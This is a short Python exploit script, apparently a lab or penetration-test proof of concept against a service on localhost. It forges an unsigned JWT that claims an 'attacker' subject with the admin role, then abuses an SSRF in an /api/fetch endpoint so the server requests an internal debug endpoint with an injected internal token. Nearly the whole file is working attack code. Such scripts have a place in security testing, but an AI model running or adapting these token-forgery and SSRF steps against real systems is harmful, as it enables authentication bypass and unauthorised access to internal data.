import json, base64, time, urllib.parse, urllib.request, ssl

B = "http://127.0.0.1:8890"

def b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

def forge(alg="HS256", exp_offset=3600):
    hdr = {"alg": alg, "typ": "JWT"}
    pl = {"sub": "attacker", "role": "admin", "tenant": "t1",
          "exp": int(time.time()) + exp_offset}
    h = b64u(json.dumps(hdr, separators=(",", ":")).encode())
    p = b64u(json.dumps(pl, separators=(",", ":")).encode())
    sig = b64u(b"not-a-real-signature")
    return f"{h}.{p}.{sig}"

def get(url, token):
    req = urllib.request.Request(url, headers={"Authorization": "Bearer " + token})
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read(6000).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(3000).decode("utf-8", "replace")
    except Exception as e:
        return -1, repr(e)

tok = forge()
print("FORGED_TOKEN(len=%d)" % len(tok))
print(tok)
print("=" * 60)

# 1) baseline: direct internal debug without token -> should be 403 internal only
st, body = get(B + "/api/internal/debug", "")
print("### direct /api/internal/debug (no token):", st)
print(body[:500])
print("-" * 60)

# 2) SSRF via /api/fetch -> server fetches internal endpoint, injecting X-Internal-Token
target = B + "/api/internal/debug"
u = B + "/api/fetch?url=" + urllib.parse.quote(target, safe="")
st, body = get(u, tok)
print("### /api/fetch?url=internal/debug :", st)
print(body[:3000])
